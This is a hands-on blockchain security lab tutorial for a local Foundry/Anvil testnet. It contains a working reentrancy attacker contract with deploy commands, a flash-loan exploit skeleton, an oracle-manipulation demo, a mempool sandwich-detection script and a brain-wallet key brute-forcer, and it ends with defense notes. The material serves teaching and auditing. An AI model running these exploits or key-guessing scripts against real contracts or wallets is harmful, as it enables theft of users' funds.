# Blockchain & Crypto Hacking — Lab

## Overview

Blockchain/crypto hacking targets smart contracts, wallets, exchanges, bridges, and consensus mechanisms. Smart contract exploits have caused billions in losses. All labs against your **own testnet contracts** (never mainnet).

---

## 1. Setup: Foundry + Anvil Local Testnet

```bash
# Install Foundry
curl -L https://foundry.paradigm.xyz | bash
foundryup

# Create project
forge init blockchain_lab
cd blockchain_lab

# Start local Ethereum node (Anvil)
anvil --port 8545 &
# Accounts with 10,000 ETH pre-funded, private keys printed on startup

# In another terminal:
export RPC_URL="http://localhost:8545"
export PRIVATE_KEY="0xac0974bec39a17e36ba4a6b4d238ff944bacb478cbed5efcae784d7bf4f2ff80"  # Anvil default #0
```

---

## 2. Smart Contract Vulnerabilities

### Reentrancy Attack — The Most Famous (DAO Hack, $60M)

A contract calls an external contract before updating its own state. The external contract calls back into the original contract before the first call completes.

#### Vulnerable Contract

```solidity
// src/Victim.sol — Vulnerable vault
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

contract VulnVault {
    mapping(address => uint256) public balances;

    function deposit() public payable {
        balances[msg.sender] += msg.value;
    }

    function withdraw() public {
        uint256 bal = balances[msg.sender];
        require(bal > 0, "Insufficient balance");

        // VULNERABLE: Sends ETH BEFORE updating state
        (bool sent, ) = msg.sender.call{value: bal}("");
        require(sent, "Failed to send");

        balances[msg.sender] = 0;  // State updated AFTER external call
    }

    function getBalance() public view returns (uint256) {
        return address(this).balance;
    }
}
```

#### Attacker Contract

```solidity
// src/Attacker.sol — Reentrancy exploit
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

interface IVulnVault {
    function deposit() external payable;
    function withdraw() external;
    function getBalance() external view returns (uint256);
}

contract ReentrancyAttacker {
    IVulnVault public immutable vault;
    address public immutable owner;

    constructor(address _vault) {
        vault = IVulnVault(_vault);
        owner = msg.sender;
    }

    function attack() external payable {
        require(msg.value >= 1 ether, "Need at least 1 ether");
        vault.deposit{value: 1 ether}();
        vault.withdraw();  // Triggers reentrancy
    }

    // Called when vault sends us ETH
    receive() external payable {
        if (address(vault).balance >= 1 ether) {
            vault.withdraw();  // Re-enter before first withdraw finishes!
        }
    }

    function withdrawStolen() external {
        require(msg.sender == owner, "Not owner");
        payable(owner).transfer(address(this).balance);
    }
}
```

#### Deploy and Test with Foundry

```bash
# Compile
forge build

# Deploy vulnerable vault
forge create --rpc-url $RPC_URL --private-key $PRIVATE_KEY src/Victim.sol:VulnVault
# Note the deployed address: e.g., 0x5FbDB2315678afecb367f032d93F642f64180aa3

# Fund vault with some ETH from another account
cast send --rpc-url $RPC_URL --private-key 0x59c6995e998f97a5a0044966f0945389dc9e86dae88c7a8412f4603b6b78690d \
  0xVAULT_ADDRESS "deposit()" --value 10ether

# Deploy attacker
forge create --rpc-url $RPC_URL --private-key $PRIVATE_KEY src/Attacker.sol:ReentrancyAttacker \
  --constructor-args 0xVAULT_ADDRESS

# Execute attack
cast send --rpc-url $RPC_URL --private-key $PRIVATE_KEY \
  0xATTACKER_ADDRESS "attack()" --value 1ether

# Check vault balance (should be drained!)
cast call --rpc-url $RPC_URL 0xVAULT_ADDRESS "getBalance()"
```

#### Foundry Test (forge test)

```solidity
// test/ReentrancyTest.t.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";
import "../src/Victim.sol";
import "../src/Attacker.sol";

contract ReentrancyTest is Test {
    VulnVault public vault;
    ReentrancyAttacker public attacker;

    function setUp() public {
        vault = new VulnVault();
        attacker = new ReentrancyAttacker(address(vault));

        // Fund vault from another address
        vm.deal(address(this), 10 ether);
        vault.deposit{value: 10 ether}();
    }

    function testReentrancy() public {
        uint256 vaultBalanceBefore = address(vault).balance;
        console.log("Vault balance before:", vaultBalanceBefore);

        // Attack with 1 ether
        vm.deal(address(attacker), 1 ether);
        attacker.attack{value: 1 ether}();

        uint256 vaultBalanceAfter = address(vault).balance;
        console.log("Vault balance after:", vaultBalanceAfter);

        // Vault should be drained
        assertLt(vaultBalanceAfter, vaultBalanceBefore);
        console.log("[+] Reentrancy attack successful!");
    }

    // Fund test accounts
    receive() external payable {}
}
```

```bash
# Run the test
forge test --match-test testReentrancy -vvvv
```

---

## 3. Flash Loan Attack (Foundry Simulation)

Borrow large amounts without collateral (must repay within one transaction).

```solidity
// src/FlashLoanExploit.sol
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

interface IERC20 {
    function transfer(address to, uint256 amount) external returns (bool);
    function balanceOf(address account) external view returns (uint256);
}

interface IUniswapV2Pair {
    function swap(uint amount0Out, uint amount1Out, address to, bytes calldata data) external;
}

contract FlashLoanExploit {
    address public owner;

    constructor() {
        owner = msg.sender;
    }

    function executeFlashLoan(address pair, uint256 borrowAmount) external {
        // Request flash loan by calling swap with amount0Out = borrowAmount
        IUniswapV2Pair(pair).swap(borrowAmount, 0, address(this), abi.encode(borrowAmount));
    }

    // Called by the pair contract during flash loan
    function uniswapV2Call(address sender, uint256 amount0, uint256 amount1, bytes calldata data) external {
        // Your arbitrage / manipulation logic here
        // Example: dump borrowed tokens on one DEX, buy on another

        // Must repay with fee: amount * 1000 / 997 + 1
        uint256 fee = (amount0 * 3) / 997 + 1;
        uint256 repayAmount = amount0 + fee;

        // Transfer repayment back to pair
        // IERC20(token).transfer(msg.sender, repayAmount);

        // Keep the profit
    }
}
```

---

## 4. Oracle Manipulation

Manipulate price feeds (Uniswap spot price) to exploit lending protocols.

```solidity
// src/OracleManipulation.t.sol — Foundry test
// SPDX-License-Identifier: MIT
pragma solidity ^0.8.13;

import "forge-std/Test.sol";

contract OracleManipTest is Test {
    // Simulated DEX pair
    uint256 reserve0 = 1000 ether;  // Token A
    uint256 reserve1 = 1000 ether;  // Token B

    function getSpotPrice() public view returns (uint256) {
        // Uniswap V2 spot price: reserve1 / reserve0
        return (reserve1 * 1e18) / reserve0;
    }

    function testOracleManipulation() public {
        console.log("=== Oracle Manipulation Demo ===");

        uint256 priceBefore = getSpotPrice();
        console.log("Price before manipulation:", priceBefore);

        // Manipulate: dump 900 token A, buy 450 token B
        // This drastically skews the ratio
        uint256 dumpAmount = 900 ether;
        uint256 amountOut = (dumpAmount * 997 * reserve1) / (reserve0 * 1000 + dumpAmount * 997);

        reserve0 += dumpAmount;
        reserve1 -= amountOut;

        uint256 priceAfter = getSpotPrice();
        console.log("Price after manipulation: ", priceAfter);
        console.log("Price change: ", ((priceBefore - priceAfter) * 100) / priceBefore, "%");
        console.log("[+] If protocol uses spot price, it now thinks collateral is worth much more");

        // Lending protocol now sees:
        // Collateral value = manipulated price * amount
        // Allows borrowing far more than collateral is actually worth
    }
}
```

---

## 5. Front-Running / MEV (Maximal Extractable Value)

Mempool transactions are visible before inclusion. Bots front-run profitable transactions.

```python
#!/usr/bin/env python3
# mev_monitor.py — Watch mempool for sandwich opportunities
from web3 import Web3
from web3.middleware import geth_poa_middleware
import time
import json

RPC = "http://localhost:8545"  # or your mainnet endpoint
w3 = Web3(Web3.HTTPProvider(RPC))

# Common DEX router addresses (Uniswap V2 on mainnet)
UNISWAP_V2_ROUTER = "0x7a250d5630B4cF539739dF2C5dAcb4c659F2488D"

# Swap function signature hash
SWAP_SIG = Web3.keccak(text="swapExactETHForTokens(uint256,address[],address,uint256)")[:4].hex()

def check_mempool():
    """Monitor pending transactions for large swaps"""
    print("[*] Monitoring mempool for sandwich opportunities...")

    # On Anvil/Fork, use pending block
    pending_filter = w3.eth.filter('pending')

    while True:
        try:
            for tx_hash in pending_filter.get_new_entries():
                tx = w3.eth.get_transaction(tx_hash)

                # Check if it's a swap on Uniswap
                if tx.to and tx.to.lower() == UNISWAP_V2_ROUTER.lower():
                    if tx.input.hex().startswith(SWAP_SIG):
                        value_eth = w3.from_wei(tx.value, 'ether')
                        if value_eth > 1:  # Only interested in large swaps
                            print(f"\n[!] Large swap detected!")
                            print(f"    TX: {tx_hash.hex()}")
                            print(f"    From: {tx['from']}")
                            print(f"    Value: {value_eth} ETH")
                            print(f"    Gas price: {w3.from_wei(tx.gasPrice, 'gwei')} gwei")

                            # Sandwich strategy:
                            # 1. Front-run: submit buy tx with higher gas
                            # 2. Wait for victim tx to execute (increases price)
                            # 3. Back-run: submit sell tx at higher price
                            print(f"    [*] Sandwich opportunity — submit front-run + back-run with higher gas")

        except Exception as e:
            print(f"Error: {e}")
            time.sleep(1)

def is_large_swap(tx):
    """Check if transaction is a large swap"""
    # Decode input data — simplified check
    value = w3.from_wei(tx.get('value', 0), 'ether')
    return value > 1

if __name__ == "__main__":
    print(f"[*] Connected to {RPC}")
    print(f"[*] Chain ID: {w3.eth.chain_id}")
    print(f"[*] Latest block: {w3.eth.block_number}")
    check_mempool()
```

---

## 6. Automated Smart Contract Scanning

```bash
# Slither — static analysis (Trail of Bits)
pip install slither-analyzer
slither src/Victim.sol
slither src/Victim.sol --detect reentrancy-eth
slither src/Victim.sol --detect reentrancy-no-eth
slither src/Victim.sol --detect timestamp
slither src/Victim.sol --detect unchecked-transfer
slither src/Victim.sol --print human-summary

# Mythril — symbolic execution (ConsenSys)
docker pull mythril/myth
docker run -v $(pwd):/src mythril/myth analyze /src/src/Victim.sol

# Aderyn — Rust-based Solidity scanner
cargo install aderyn
aderyn src/

# Echidna — fuzzing (Trail of Bits)
echo 'test_echidna()' > test/crytic/EchidnaTest.sol
docker pull trailofbits/echidna
docker run -v $(pwd):/code trailofbits/echidna echidna-test /code/src/Victim.sol
```

---

## 7. Private Key Theft Techniques

```python
#!/usr/bin/env python3
# key_check.py — Check common weak keys / brain wallets
from web3 import Web3
from eth_account import Account
import hashlib

w3 = Web3(Web3.HTTPProvider("http://localhost:8545"))

# 1. Check trivial keys
trivial_keys = [
    "0x0000000000000000000000000000000000000000000000000000000000000001",
    "0x0000000000000000000000000000000000000000000000000000000000000002",
    "0x0000000000000000000000000000000000000000000000000000000000000003",
    # ... more in real attacks
]

print("[*] Checking trivial private keys...")
for key in trivial_keys:
    acct = Account.from_key(key)
    balance = w3.eth.get_balance(acct.address)
    if balance > 0:
        print(f"  [!] FUNDED: {acct.address} — {w3.from_wei(balance, 'ether')} ETH")

# 2. Brain wallet brute force
print("\n[*] Testing brain wallets...")
passwords = ["password", "password123", "12345678", "bitcoin", "ethereum",
             "admin", "test", "qwerty", "letmein", "monkey", "dragon"]

for pwd in passwords:
    key_hex = hashlib.sha256(pwd.encode()).hexdigest()
    acct = Account.from_key("0x" + key_hex)
    balance = w3.eth.get_balance(acct.address)
    if balance > 0:
        print(f"  [!] Brain wallet '{pwd}' -> {acct.address}: {w3.from_wei(balance, 'ether')} ETH")

print("[+] Check complete")
```

---

## 8. Block Explorers & Transaction Analysis

```python
#!/usr/bin/env python3
# tx_analyzer.py — Analyze blockchain transactions
from web3 import Web3

w3 = Web3(Web3.HTTPProvider("http://localhost:8545"))

# Analyze a specific transaction
tx_hash = "0xYOUR_TX_HASH"
tx = w3.eth.get_transaction(tx_hash)
receipt = w3.eth.get_transaction_receipt(tx_hash)

print(f"Transaction: {tx_hash}")
print(f"  From:      {tx['from']}")
print(f"  To:        {tx.to}")
print(f"  Value:     {w3.from_wei(tx.value, 'ether')} ETH")
print(f"  Gas used:  {receipt.gasUsed}")
print(f"  Status:    {'Success' if receipt.status == 1 else 'Failed'}")
print(f"  Block:     {tx.blockNumber}")

# Input data analysis
if tx.input and len(tx.input) > 4:
    selector = tx.input[:4].hex()
    data = tx.input[4:].hex()
    print(f"  Selector:  {selector}")
    print(f"  Data:      {data[:64]}...")

# Event logs
print(f"\n  Event logs ({len(receipt.logs)}):")
for log in receipt.logs[:5]:
    print(f"    Address: {log.address}")
    print(f"    Topic 0: {log.topics[0].hex()}")  # Event signature hash
```

---

## Historical DeFi Exploits

| Hack | Year | Loss | Vector |
|---|---|---|---|
| DAO | 2016 | $60M | Reentrancy |
| Parity Multi-sig Wallet | 2017 | $300M frozen | Logic error (initWallet) |
| Ronin Bridge | 2022 | $600M | Private key compromise (5/9 validators) |
| Wormhole Bridge | 2022 | $320M | Signature verification bypass |
| Mango Markets | 2022 | $47M | Oracle price manipulation |
| Euler Finance | 2023 | $197M | Flash loan + donation attack |
| Mixin Network | 2023 | $200M | Cloud provider DB compromise |

---

## Blockchain Security Tools

| Tool | Purpose |
|---|---|
| **Foundry** | Solidity testing + deployment framework |
| **Anvil** | Local Ethereum node (part of Foundry) |
| **Slither** | Static analysis for Solidity (Trail of Bits) |
| **Mythril** | Symbolic execution / vulnerability scanner (ConsenSys) |
| **Echidna** | Fuzzing for smart contracts |
| **Hardhat** | Ethereum development environment (JS-based) |
| **Brownie** | Python-based smart contract framework |
| **Dedaub** | Decompiler for EVM bytecode |
| **Tenderly** | Transaction simulation + debugger |

---

## Defense Notes

- **Check-Effects-Interactions pattern** — update state BEFORE external calls
- **Use OpenZeppelin contracts** — audited, battle-tested implementations
- **TWAP price feeds** (Chainlink, Uniswap TWAP) — resist manipulation better than spot price
- **Reentrancy guards** (OpenZeppelin's `@nonReentrant`) — prevent recursive calls
- **Formal verification** — mathematically prove contract correctness
- **Time locks** — delay large withdrawals so exploits can be caught
- **Audit before launch** — professional audits catch most bugs
- After this lab: analyze any DeFi contract with Slither and see how many vulnerabilities you find
